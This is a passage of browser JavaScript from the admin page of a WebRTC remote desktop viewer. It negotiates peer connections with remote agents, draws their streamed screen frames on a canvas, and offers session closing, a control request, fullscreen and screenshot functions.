
        channelLabel: channel.label,
        channelId: channel.id,
        channelProtocol: channel.protocol,
        channelState: channel.readyState,
        bufferedAmount: channel.bufferedAmount,

        peerConnectionState: pc.connectionState,
        iceConnectionState: pc.iceConnectionState,
        signalingState: pc.signalingState,

        sctpTransportState: pc.sctp?.transport?.state || 'unavailable',

        websocketState: ws.readyState,

        pageVisibility: typeof document !== 'undefined'
            ? document.visibilityState
            : 'unavailable',

        browserOnline: typeof navigator !== 'undefined'
            ? navigator.onLine
            : 'unavailable',

        timestamp: new Date().toISOString()
    });
};

    channel.onerror = (error) => {
        reportChannel('DATA_CHANNEL_ERROR', {
            error: error?.message || String(error)
        });
    };

  channel.onmessage = async (message) => {
    try {
        if (typeof message.data === 'string') {
            const response = JSON.parse(message.data);
            logAdmin('[WEBRTC] Received:', response.type);
            return;
        }

        await renderIncomingFrame(targetId, message.data);

    } catch (error) {
        reportChannel('FRAME_RENDER_ERROR', {
            error: error?.message || String(error)
        });
    }
};
};

    pc.ontrack = (event) => {
        logAdmin('Remote WebRTC video track received.');
        logAdmin('Video tracks:', event.streams?.length || 0);
    };

    logAdmin('Sending JOIN request:', targetId);

    sendAdminMessage({
        type: 'join',
        targetId
    });
}

// ==========================================
// HANDLE AGENT OFFER
// ==========================================


async function handleRemoteOffer(data) {
    const targetId = data.targetId || data.id;
    const offer = data.sdp || data.offer;

     const session = sessions[targetId];

    if (!targetId || !offer) {
        logAdmin('Invalid offer received:', data);
        return;
    }

   

    if (!session || !session.pc) {
        logAdmin('Offer received without active session:', targetId);
        return;
    }

    const pc = session.pc;
   

if (
    !session ||
    !session.pc ||
    session.sessionId !== String(data.sessionId || '')
) {
    logAdmin('Offer does not match this viewer session:', {
        targetId,
        receivedSessionId: data.sessionId,
        expectedSessionId: session?.sessionId
    });
    return;
}

    try {
        logAdmin('Received offer from agent:', targetId);

        await pc.setRemoteDescription(
            new RTCSessionDescription(offer)
        );

        logAdmin('Remote description successfully set.');

        for (const candidate of session.candidates || []) {
            await pc.addIceCandidate(
                new RTCIceCandidate(candidate)
            );
        }

        session.candidates = [];

        const answer = await pc.createAnswer();

        await pc.setLocalDescription(answer);

        logAdmin('Local answer created.');

        sendAdminMessage({
            type: 'answer',
            targetId,
            sessionId: session.sessionId,
            sdp: pc.localDescription
        });

        logAdmin('Answer sent to signaling server.');

    } catch (error) {
        console.error('[WEBRTC] Offer handling failed:', error);
        showSessionError('Failed to negotiate WebRTC connection.');
    }
}


// ==========================================
// HANDLE AGENT ICE CANDIDATES
// ==========================================


async function handleRemoteCandidate(data) {
    const targetId = data.targetId || data.id;

    if (!targetId || !data.candidate) return;

   const session = sessions[targetId];

if (
    !session ||
    !session.pc ||
    session.sessionId !== String(data.sessionId || '')
) {
    return;
}

    const pc = session.pc;

    // Ensure candidate queue exists.
    if (!session.candidates) {
        session.candidates = [];
    }

    try {
        if (!pc.remoteDescription) {
            session.candidates.push(data.candidate);
            logAdmin('ICE candidate queued until remote description.');
            return;
        }

        await pc.addIceCandidate(
            new RTCIceCandidate(data.candidate)
        );

        logAdmin('Remote ICE candidate successfully added.');

    } catch (error) {
        console.error('[WEBRTC] ICE candidate error:', error);
    }
}


// ==========================================
// RENDER INCOMING JPEG FRAMES
// ==========================================

async function renderIncomingFrame(targetId, frameData) {
    const session = sessions[targetId];

    if (!session || !screenCanvas || activeTargetId !== targetId) {
        return;
    }

    let bitmap;

    try {
        let blob;

        if (frameData instanceof Blob) {
            blob = frameData;
        } else if (frameData instanceof ArrayBuffer) {
            blob = new Blob([frameData], { type: 'image/jpeg' });
        } else if (ArrayBuffer.isView(frameData)) {
            blob = new Blob([frameData], { type: 'image/jpeg' });
        } else {
            console.warn('[SCREEN] Unsupported frame format:', typeof frameData);
            return;
        }

        bitmap = await createImageBitmap(blob);

        // Recheck after asynchronous decoding.
        if (sessions[targetId] !== session || activeTargetId !== targetId) {
            return;
        }

        const ctx = screenCanvas.getContext('2d');

        if (
            screenCanvas.width !== bitmap.width ||
            screenCanvas.height !== bitmap.height
        ) {
            screenCanvas.width = bitmap.width;
            screenCanvas.height = bitmap.height;
        }

        ctx.drawImage(
            bitmap,
            0,
            0,
            screenCanvas.width,
            screenCanvas.height
        );

        session.frameCount++;

        if (!frameReceived) {
            frameReceived = true;

            if (connectingState) {
                connectingState.style.display = 'none';
            }

            if (sessionTitle) {
                sessionTitle.classList.add('connected');
            }

            const machineName =
                document.getElementById('modalMachineName');

            if (machineName) {
                machineName.textContent =
                    'Session: ' + targetId + ' 🟢 Connected';
            }

            logAdmin('FIRST REMOTE FRAME RENDERED.');
        }

        if (
            session.frameCount === 1 ||
            session.frameCount % 100 === 0
        ) {
            logAdmin('Frames rendered:', session.frameCount);
        }
    } catch (error) {
        console.error('[SCREEN] JPEG rendering error:', error);
    } finally {
        if (bitmap) {
            bitmap.close();
        }
    }
}

// ==========================================
// SESSION ERROR DISPLAY
// ==========================================

function showSessionError(message) {
    logAdmin('Session error:', message);

    if (!connectingState) return;

    connectingState.style.display = 'flex';

    const heading = connectingState.querySelector('h2');
    const paragraph = connectingState.querySelector('p');

    if (heading) heading.textContent = 'Connection Problem';
    if (paragraph) paragraph.textContent = message;
}

// ==========================================
// CLOSE ACTIVE SESSION
// ==========================================

function closeSession(event) {
    if (event) event.stopPropagation();

    const targetId = activeTargetId;
    const session = targetId ? sessions[targetId] : null;

    if (session) {
        // Tell the server to remove only this admin's viewer session.
        sendAdminMessage({
            type: 'leave',
            targetId,
            sessionId: session.sessionId
        });

        try {
            if (session.channel && session.channel.readyState !== 'closed') {
                session.channel.close();
            }
        } catch (error) {
            console.error('[SESSION END] DataChannel close failed:', error);
        }

        try {
            if (session.pc) session.pc.close();
        } catch (error) {
            console.error('[SESSION END] Peer close failed:', error);
        }

        delete sessions[targetId];
    }

    if (targetId && users[targetId]) {
        users[targetId].sessionActive = false;
    }

    const modal = document.getElementById('sessionModal');
    if (modal) modal.classList.remove('active');

    activeTargetId = null;
    frameReceived = false;

    if (screenCanvas) {
        const ctx = screenCanvas.getContext('2d');
        ctx.fillStyle = '#05080e';
        ctx.fillRect(0, 0, screenCanvas.width, screenCanvas.height);
    }

    if (connectingState) {
        connectingState.style.display = 'flex';

        const heading = connectingState.querySelector('h2');
        const paragraph = connectingState.querySelector('p');

        if (heading) heading.textContent = 'Session Ended';
        if (paragraph) paragraph.textContent = 'The remote viewing session has ended.';
    }

    renderUsers();
}

function requestControl(event) {
    if (event) event.stopPropagation();

    const targetId = activeTargetId;
    const session = targetId ? sessions[targetId] : null;

    if (!session || ws.readyState !== WebSocket.OPEN) {
        logAdmin('Cannot request control: no active viewer session.');
        return;
    }

    sendAdminMessage({
        type: 'request_control',
        targetId,
        sessionId: session.sessionId
    });

    logAdmin('Control requested for:', targetId);
}

// ==========================================
// FILTER USER TABLE
// ==========================================

function filterTable() {
    const searchInput = document.getElementById('searchInput');

    if (!searchInput) return;

    const searchTerm = searchInput.value.toLowerCase();

    const rows = document.querySelectorAll('.table-row');

    rows.forEach(row => {
        const text = row.textContent.toLowerCase();

        row.style.display =
            text.includes(searchTerm) ? '' : 'none';
    });
}

// ==========================================
// KEYBOARD FOCUS
// ==========================================

function focusInput() {
    if (!screenCanvas) return;

    screenCanvas.tabIndex = 0;
    screenCanvas.focus();

    logAdmin('Canvas focused for keyboard input.');
}

// ==========================================
// FULLSCREEN
// ==========================================

async function toggleFullScreen() {
    const container = document.getElementById('videoScreenContainer');

    if (!container) return;

    try {
        if (!document.fullscreenElement) {
            await container.requestFullscreen();
        } else {
            await document.exitFullscreen();
        }
    } catch (error) {
        console.error('[ADMIN] Fullscreen error:', error);
    }
}

// ==========================================
// CANVAS SCREENSHOT
// ==========================================

function takeScreenshot() {
    if (!screenCanvas || !frameReceived) {
        alert('No remote desktop frame is available.');
        return;
    }

    screenCanvas.toBlob(blob => {
        if (!blob) {
            alert('Screenshot could not be generated.');
            return;
        }

        const url = URL.createObjectURL(blob);
        const link = document.createElement('a');

        link.href = url;
        link.download = 'remote_desktop_' + Date.now() + '.png';

        document.body.appendChild(link);
        link.click();
        link.remove();

        setTimeout(() => URL.revokeObjectURL(url), 1000);
    }, 'image/png');
}

console.log('[ADMIN] Remote desktop controller initialized.');

</script>


</body>
</html>
`;
